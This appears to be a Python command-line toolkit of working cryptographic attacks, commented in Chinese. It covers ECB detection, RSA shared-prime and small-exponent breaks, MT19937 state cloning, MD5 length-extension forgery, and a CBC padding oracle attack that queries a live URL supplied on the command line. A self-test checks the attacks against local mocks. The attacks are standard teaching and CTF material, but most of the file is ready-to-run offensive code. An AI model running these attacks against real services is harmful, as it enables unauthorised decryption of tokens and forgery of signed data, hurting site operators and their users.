#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""crypto_attack.py — ECB 检测 / RSA 共享素数 / RSA 小指数 / MT19937 克隆 / CBC padding oracle / MD5 长度扩展"""
import argparse, json, math, re, struct, sys, urllib.request, urllib.error

def ecb_detect(data: bytes, bs=16):
    blocks = [data[i:i+bs] for i in range(0, len(data)-bs+1, bs)]
    uniq = len(set(blocks)); dup = len(blocks) - uniq
    ratio = dup / max(1, len(blocks))
    return {"blocks": len(blocks), "unique": uniq, "dupBlocks": dup, "ratio": round(ratio, 4), "ecb": dup > 0 and ratio >= 0.05}

def parse_bytes(s):
    s = s.strip()
    if s.startswith("0x"): s = s[2:]
    if re.fullmatch(r"[0-9a-fA-F]+", s) and len(s) % 2 == 0: return bytes.fromhex(s)
    try: return open(s, "rb").read()
    except Exception: return s.encode()

def int_arg(s):
    return int(str(s), 0)

def isqrt(n): return math.isqrt(n)
def iroot(n, k):
    if n < 0: raise ValueError("negative")
    if n == 0: return 0
    x = 1 << ((n.bit_length() + k - 1) // k)
    while True:
        y = ((k - 1) * x + n // pow(x, k - 1)) // k
        if y >= x: break
        x = y
    while pow(x, k) > n: x -= 1
    while pow(x + 1, k) <= n: x += 1
    return x

def rsa_shared(n1, n2, e=65537, c=None):
    g = math.gcd(n1, n2)
    out = {"n1": hex(n1), "n2": hex(n2), "gcd": g, "shared": g > 1}
    if g > 1 and g not in (1, n1, n2):
        p = g; q = n1 // g
        phi = (p - 1) * (q - 1)
        try: d = pow(e, -1, phi)
        except Exception: d = None
        out.update({"p": p, "q": q, "d": d})
        if c is not None and d is not None:
            m = pow(c, d, n1); out["m"] = m
            try: out["plaintext"] = m.to_bytes((m.bit_length() + 7)//8, "big").decode("utf-8", "replace")
            except Exception: pass
    return out

def rsa_small_e(n, c, e=3):
    m = iroot(c, e)
    return {"n": hex(n), "c": hex(c), "e": e, "m": m, "exact": pow(m, e) == c, "plaintext": m.to_bytes((m.bit_length()+7)//8, "big").decode("utf-8", "replace")}

# ---- MT19937 ----
def unshift_right(y, shift):
    x = y
    for _ in range(5): x = y ^ (x >> shift)
    return x & 0xffffffff
def unshift_left(y, shift, mask):
    x = y
    for _ in range(5): x = (y ^ ((x << shift) & mask)) & 0xffffffff
    return x
def untemper(y):
    y = unshift_right(y, 18); y = unshift_left(y, 15, 0xefc60000); y = unshift_left(y, 7, 0x9d2c5680); y = unshift_right(y, 11); return y & 0xffffffff
def twist(state):
    mt = list(state)
    for i in range(624):
        y = (mt[i] & 0x80000000) + (mt[(i+1) % 624] & 0x7fffffff)
        mt[i] = mt[(i+397) % 624] ^ (y >> 1)
        if y % 2: mt[i] ^= 0x9908b0df
    return mt
def temper(y):
    y ^= y >> 11; y ^= (y << 7) & 0x9d2c5680; y ^= (y << 15) & 0xefc60000; y ^= y >> 18; return y & 0xffffffff
def mt_clone(outputs, count=5):
    if len(outputs) < 624: return {"ok": False, "error": "need >=624 outputs", "got": len(outputs)}
    state = [untemper(x & 0xffffffff) for x in outputs[:624]]
    mt = twist(state)
    preds = [temper(mt[i % 624]) for i in range(count)]
    return {"ok": True, "state": state, "predicted": preds}

# ---- MD5 length extension ----
K = [int(abs(math.sin(i+1)) * (2**32)) & 0xffffffff for i in range(64)]
S = [7,12,17,22]*4 + [5,9,14,20]*4 + [4,11,16,23]*4 + [6,10,15,21]*4
def rol(x, n): return ((x << n) | (x >> (32 - n))) & 0xffffffff
def md5_block(state, block):
    a, b, c, d = state
    M = list(struct.unpack("<16I", block))
    A, B, C, D = a, b, c, d
    for i in range(64):
        if i < 16: f = (B & C) | ((~B) & D); g = i
        elif i < 32: f = (D & B) | ((~D) & C); g = (5*i + 1) % 16
        elif i < 48: f = B ^ C ^ D; g = (3*i + 5) % 16
        else: f = C ^ (B | (~D)); g = (7*i) % 16
        f = (f + A + K[i] + M[g]) & 0xffffffff
        A, D, C, B = D, C, B, (B + rol(f, S[i])) & 0xffffffff
    return [(a + A) & 0xffffffff, (b + B) & 0xffffffff, (c + C) & 0xffffffff, (d + D) & 0xffffffff]
def md5_padding(msg_len):
    pad = b"\x80"; pad += b"\x00" * ((56 - (msg_len + 1) % 64) % 64); pad += struct.pack("<Q", (msg_len * 8) & 0xffffffffffffffff); return pad
def md5_extend(digest_hex, orig_len, append: bytes):
    state = list(struct.unpack("<4I", bytes.fromhex(digest_hex)))
    glue = md5_padding(orig_len)
    total_len = orig_len + len(glue) + len(append)
    data = append + md5_padding(total_len)
    for i in range(0, len(data), 64):
        state = md5_block(state, data[i:i+64])
    new_hash = b"".join(struct.pack("<I", x) for x in state).hex()
    return {"new_hash": new_hash, "glue_hex": glue.hex(), "append_hex": append.hex(), "new_message_hex": (glue + append).hex(), "new_message_len": total_len}

def _pkcs7_unpad(pt: bytes):
    if not pt: raise ValueError("empty plaintext")
    pad = pt[-1]
    if pad < 1 or pad > len(pt) or pt[-pad:] != bytes([pad]) * pad: raise ValueError("invalid padding")
    return pt[:-pad]

def padding_oracle_decrypt(ct: bytes, bs: int, oracle, log=None):
    """CBC padding oracle 恢复明文（逐字节）。oracle(candidate_ciphertext) -> bool。"""
    if bs < 2: raise ValueError("block size must be >= 2")
    if len(ct) < 2 * bs or len(ct) % bs: raise ValueError("ciphertext must be >=2 blocks and a multiple of block size")
    blocks = [ct[i:i+bs] for i in range(0, len(ct), bs)]
    plain_blocks = []
    queries = 0
    for bi in range(len(blocks) - 1, 0, -1):
        C = blocks[bi]; Cprev = blocks[bi - 1]; P = bytearray(bs)
        for pad in range(1, bs + 1):
            pos = bs - pad
            found = None
            for g in range(256):
                cc = bytearray(C)
                # 已恢复的位置 j>pos 设置中间值 = pad：C'[j] = C[j] ^ P[j] ^ pad
                for j in range(pos + 1, bs):
                    cc[j] = C[j] ^ P[j] ^ pad
                cc[pos] = C[pos] ^ g ^ pad
                cand = b"".join(blocks[:bi-1]) + bytes(cc) + C
                queries += 1
                if oracle(cand):
                    if pad == 1 and pos > 0:
                        # 排除原本为 0x02 padding 的假阳性：翻转前一个字节仍有效才是真正 0x01
                        test = bytearray(cc); test[pos - 1] ^= 0x01
                        cand2 = b"".join(blocks[:bi-1]) + bytes(test) + C
                        queries += 1
                        if not oracle(cand2): continue
                    found = g; break
            if found is None:
                raise RuntimeError(f"padding oracle failed at block {bi} byte {pos}")
            P[pos] = found
            if log: log(f"block={bi} pos={pos} pad={pad} byte=0x{found:02x} queries={queries}")
        # P[pos]=g = C'[pos]^C[pos]^pad；中间值 I = C ^ P；明文 = I ^ Cprev
        plain_blocks.insert(0, bytes(C[j] ^ P[j] ^ Cprev[j] for j in range(bs)))
    full = b"".join(plain_blocks)
    try: clean = _pkcs7_unpad(full)
    except ValueError: clean = full
    return {"plaintext_hex": full.hex(), "plaintext": full.decode("utf-8", "replace"),
            "unpadded_hex": clean.hex(), "unpadded": clean.decode("utf-8", "replace"), "queries": queries}

def padding_oracle(args):
    import time
    url = args.url; token = bytearray.fromhex(args.token); bs = args.block
    param = args.token_param or "ct"; mode = args.mode or "status"; match = args.match or ""
    timeout = max(1, int(getattr(args, "timeout", 8)))
    delay = max(0.0, float(getattr(args, "delay", 0.0) or 0.0))
    do_log = bool(getattr(args, "log", False))
    def valid(ct):
        ok = False
        try:
            req = urllib.request.Request(url + ("&" if "?" in url else "?") + param + "=" + ct.hex(), headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=timeout) as r:
                body = r.read().decode("utf-8", "replace"); status = r.getcode(); ln = len(body)
            if mode == "status": ok = status == int(match or 200)
            elif mode == "length": ok = ln == int(match)
            elif mode == "body": ok = (match in body) if match else False
            else: ok = (match in body) if match else ("error" not in body.lower())
        except urllib.error.HTTPError as e:
            try: body = e.read().decode("utf-8", "replace")
            except Exception: body = ""
            status = e.code; ln = len(body)
            if mode == "status": ok = status == int(match or 200)
            elif mode == "length": ok = ln == int(match)
            elif mode == "body": ok = (match in body) if match else False
            else: ok = (match in body) if match else ("error" not in body.lower())
        except Exception:
            ok = False
        finally:
            if delay: time.sleep(delay)
        return ok
    res = padding_oracle_decrypt(bytes(token), bs, valid, log=(lambda msg: print(msg, file=sys.stderr)) if do_log else None)
    res["url"] = url; res["block"] = bs; res["timeout"] = timeout; res["delay"] = delay
    return res

def selftest():
    import hashlib
    assert ecb_detect(b"A"*16 + b"A"*16 + b"B"*16 + b"B"*16)["ecb"] is True
    n = 10**18 + 3; assert rsa_small_e(n, 42**3, 3)["m"] == 42
    # MT19937: Python random uses MT; recover next outputs
    import random
    r = random.Random(12345); outs = [r.getrandbits(32) for _ in range(624)]; pred = mt_clone(outs, 3)["predicted"]; assert pred == [r.getrandbits(32) for _ in range(3)]
    # md5 extension: hash(secret+msg) extend
    secret = b"secret123"; orig = hashlib.md5(secret + b"user=guest").hexdigest()
    res = md5_extend(orig, len(secret + b"user=guest"), b"&admin=1")
    # reconstruct full message by caller: secret + orig_msg + glue + append; verify
    # glue not known from result for verification: recompute using md5_padding
    glue = md5_padding(len(secret + b"user=guest"))
    assert hashlib.md5(secret + b"user=guest" + glue + b"&admin=1").hexdigest() == res["new_hash"]
    # padding oracle: 用本地假 CBC 块密码验证完整逐字节恢复
    _d = lambda blk: bytes(b ^ 0xA5 for b in blk)
    bs = 16
    C1 = bytes(range(16))
    P1 = b"oracle-ok-1234" + b"\x02\x02"
    C0 = bytes(a ^ b for a, b in zip(_d(C1), P1))
    ct = C0 + C1
    def _mock_oracle(c):
        bl = [c[i:i+bs] for i in range(0, len(c), bs)]
        prev = bl[0]; pt = b""
        for i in range(1, len(bl)):
            pt = bytes(a ^ b for a, b in zip(_d(bl[i]), prev)); prev = bl[i]
        pad = pt[-1] if pt else 0
        return 1 <= pad <= bs and pt[-pad:] == bytes([pad]) * pad
    po = padding_oracle_decrypt(ct, bs, _mock_oracle)
    assert po["plaintext"].encode() == P1, po
    assert po["unpadded"] == "oracle-ok-1234", po
    # 多块（3 blocks）恢复校验
    C2 = bytes(reversed(range(16)))
    P2 = b"second-block!!" + b"\x02\x02"  # 14 bytes + 2 pad = 16
    # 调整 C1 使 D(C2)^C1 = P2，同时保留前一块 C0 可解（P1 任意，不影响 padding 校验）
    C1b = bytes(a ^ b for a, b in zip(_d(C2), P2))
    C0b = bytes(a ^ b for a, b in zip(_d(C1b), P1))
    po3 = padding_oracle_decrypt(C0b + C1b + C2, bs, _mock_oracle)
    assert po3["plaintext"].encode() == P1 + P2, po3
    return {"ok": True, "selftest": ["ecb", "rsa-small-e", "mt19937-clone", "md5-length-extend", "padding-oracle"]}

def main():
    ap = argparse.ArgumentParser(); sub = ap.add_subparsers(dest="mode", required=True)
    p = sub.add_parser("ecb-detect"); p.add_argument("--file"); p.add_argument("--hex"); p.add_argument("--block", type=int, default=16)
    p = sub.add_parser("rsa-shared-primes"); p.add_argument("--n1", required=True); p.add_argument("--n2", required=True); p.add_argument("--e", default="65537"); p.add_argument("--c")
    p = sub.add_parser("rsa-small-e"); p.add_argument("--n", required=True); p.add_argument("--c", required=True); p.add_argument("--e", default="3")
    p = sub.add_parser("mt19937-clone"); p.add_argument("--outputs", nargs="+", required=True); p.add_argument("--count", type=int, default=5)
    p = sub.add_parser("md5-length-extend"); p.add_argument("--orig", required=True); p.add_argument("--orig-len", type=int, required=True); p.add_argument("--append", required=True)
    p = sub.add_parser("padding-oracle"); p.add_argument("--url", required=True); p.add_argument("--token", required=True); p.add_argument("--token-param", default="ct"); p.add_argument("--block", type=int, default=16); p.add_argument("--mode", default="status"); p.add_argument("--match", default=""); p.add_argument("--timeout", type=int, default=8, help="per-request timeout seconds (default 8)"); p.add_argument("--delay", type=float, default=0.0, help="delay seconds after each oracle query (default 0)"); p.add_argument("--log", action="store_true", help="log each recovered byte to stderr")
    sub.add_parser("selftest")
    a = ap.parse_args()
    if a.mode == "ecb-detect": res = ecb_detect(parse_bytes(a.file or a.hex or ""), a.block)
    elif a.mode == "rsa-shared-primes": res = rsa_shared(int_arg(a.n1), int_arg(a.n2), int_arg(a.e), int_arg(a.c) if a.c else None)
    elif a.mode == "rsa-small-e": res = rsa_small_e(int_arg(a.n), int_arg(a.c), int_arg(a.e))
    elif a.mode == "mt19937-clone":
        outs = []
        for tok in a.outputs:
            for part in re.split(r"[,\s]+", tok.strip()):
                if part: outs.append(int(part, 0) & 0xffffffff)
        res = mt_clone(outs, a.count)
    elif a.mode == "md5-length-extend": res = md5_extend(a.orig, a.orig_len, a.append.encode())
    elif a.mode == "padding-oracle": res = padding_oracle(a)
    else: res = selftest()
    print(json.dumps(res, ensure_ascii=False, indent=2))
if __name__ == "__main__":
    try: sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception: pass
    main()
